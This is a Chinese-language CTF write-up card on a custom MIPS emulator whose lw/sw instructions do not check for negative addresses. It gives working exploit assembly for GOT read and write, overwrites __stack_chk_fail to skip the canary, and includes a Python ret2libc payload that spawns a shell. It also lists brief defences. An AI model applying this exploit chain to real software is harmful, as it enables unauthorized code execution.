---
id: ctf-pwn-mips-instruction-interpreter-lw-sw-negative-address-got-ret2libc
title: MIPS 指令模拟器 pwn：lw/sw 不校验负地址可任意读写，改 __stack_chk_fail GOT 为 ret 跳过 canary，再栈溢出 ret2libc
type: scenario
domain: ctf
path: ctf/pwn
technique: mips-instruction-interpreter-lw-sw-negative-address-got-write
tags:
- ctf
- pwn
- mips
- interpreter
- got
- stack-overflow
- ret2libc
- canary
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1459
  verified_at: '2026-12-21T06:36:40+08:00'
  notes: 已对照原文与图32/33核对：指令分派（jmp/blt/move/syscall/add/li/sub/lw/and/or/greater/sw）、lw/sw 未判负地址的漏洞点、读 GOT 与写 GOT 两段汇编、puts 泄露 libc 与 ret2libc 两次溢出 payload 均与原文一致；卡内无比赛名/题名/flag/赛事域名；domain=ctf 与 path 首段一致；无受影响版本。dedup 最近邻为不同链。
url: /docs/ctf/pwn/ctf-pwn-mips-instruction-interpreter-lw-sw-negative-address-got-ret2libc/
draft: false
kb_aliases:
- MIPS 指令模拟器 pwn
- 汇编模拟器 lw sw 任意读写
- 模拟器 lw 负地址 GOT
- stack_chk_fail GOT 改 ret
- mips interpreter pwn
- 自定义指令解释器任意读写
---

## 一句话结论

题目提供一个自写的 MIPS 指令模拟器：输入 MIPS 汇编 → 解析成二进制 → 解释执行。模拟器实现了 `lw`/`sw` 访存但没判断地址小于 0（两个大立即数相加溢出成负值），于是变成“汇编级任意地址读写”：读 GOT 并用唯一实现的 syscall（print int）打印，写 `__stack_chk_fail@GOT` 为一个 `ret` 地址。改掉 GOT 后主函数的栈溢出就不再被 canary 拦死，常规栈溢出 ROP 即可：puts 泄露 libc → ret2libc `system("/bin/sh")`。

## 原理

- 模拟器支持的指令（原文图 32 的指令分派代码）：`jmp/add/li/sub/lw/sw/and/or/greater/move/blt/syscall` 等；`syscall` 只实现了一个 `print int`（`$v0=1` 打印 `$a0`）。
- 漏洞点：`lw`/`sw` 等访存指令对寄存器中的地址没有做 <0 / 越界检查（原文：“没有判断小于0的情况”）。用两个大立即数相加发生 32 位有符号溢出得到负值地址，即可让模拟器读写其地址空间里的任意位置（如程序的 GOT）。
- 读原语：`lw $a0,$a0; li $v0,1; syscall` 打印 GOT 中的值；写原语：`move $a0,$a1; li $v0,<目标值>; sw $v0,$a0`。
- 绕过 canary：把 `___stack_chk_fail` 的 GOT 写成 `ret` 地址；栈溢出破坏 canary 后，校验失败会跳到 `ret` 而不是 abort，控制流仍按 ROP 链继续。
- 最终链：第一次溢出用 puts 打印 `printf@got`（0x0804D010）泄露 libc 并返回 main；第二次溢出 `'a'*48 + p32(system) + p32(binsh)*2` 得到 shell。
- 边界：依赖该模拟器的具体实现与指令集（32 位非 PIE，地址 0x0804xxxx）；原文用 roputils 构造栈溢出 ROP。

## 触发条件

- 题目是“输入汇编 → 解析 → 解释执行”的自定义 MIPS 模拟器，且 lw/sw 无地址边界检查。
- 有至少一个能输出的 syscall（或其它输出）可用来泄露 GOT 值。
- 程序存在栈溢出且开启了 stack canary（需要先绕过）。

## 利用步骤

1. 读模拟器指令分派代码，确认 `lw/sw` 的地址未校验、`syscall` 支持 print int。
2. 两条大立即数相加溢出成负地址，`lw` 读出并打印 GOT 值验证原语：`li $a0,1883262208; li $a1,1883262209; add $a0,$a0,$a1; lw $a0,$a0; li $v0,1; syscall`。
3. 同法把 `__stack_chk_fail@GOT` 写成 `ret` 地址（`li $v0,<ret>; sw $v0,$a0`）。
4. 触发栈溢出：泄漏后返回 main，再发第二段 payload：`'a'*48 + p32(system) + p32(binsh)*2`。

## PoC

读 GOT 的汇编（原文）：

```text
li $a0,1883262208
li $a1,1883262209
add $a0,$a0,$a1
lw $a0,$a0
li $v0,1
syscall
END
```

读后打印并写 GOT 的汇编（原文）：

```text
li $a0,1883262209
li $a1,1883262210
add $a1,$a0,$a1
move $a0,$a1
lw $a0,$a0
li $v0,1
syscall
move $a0,$a1
li $v0,134523991
sw $v0,$a0
END
```

Python 侧关键片段（原文）：

```python
puts=0x080485C0
main_addr=0x804AC23
bss_tmp=0x804DB20+0x100
pret=0x804B33B

tpayload='a'*44+p32(bss_tmp)+p32(puts)+p32(main_addr)+p32(0x0804D010)
ru('leave a comment: ')
se(tpayload+'\n')

printf=u32(p.recv(4))
base=printf-e.symbols['printf']
system=base+e.symbols['system']
binsh=base+e.search('/bin/sh').next()

rpayload='a'*48+p32(system)+p32(binsh)*2
se(rpayload+'\n')
```

## 变体与关联

- 其它指令解释器/VM pwn：[[ctf-pwn-custom-vm-opcode-native-memory-got-restart-onegadget]]、[[ctf-pwn-bytecode-interpreter-stackptr-unbounded-got-leak-onegadget-eax0]]、[[binary-pwn-sandbox-escape-spim-instruction-pointer-type-confusion-unlink-got-mprotect]]。
- 改 `__stack_chk_fail` GOT 的其他思路：[[binary-pwn-stack-stack-chk-fail-got-reenter-vuln-ret-second-overflow-jmp-rsp]]。
- 变体：把 GOT 改成别的 ret gadget 或直接改成 system/one_gadget 亦同理。

## 检测与防御

- 模拟器实现中访存前做地址上下界的无符号比较，并把可访问内存限制在模拟内存范围内。
- 不要把关键数据放进模拟器可任意读写的宿主地址空间；可用进程隔离/seccomp 限定模拟器权限。
- 宿主程序开全保护（canary、PIE、Full RELRO），并审计自定义解释器的每个 opcode 边界。
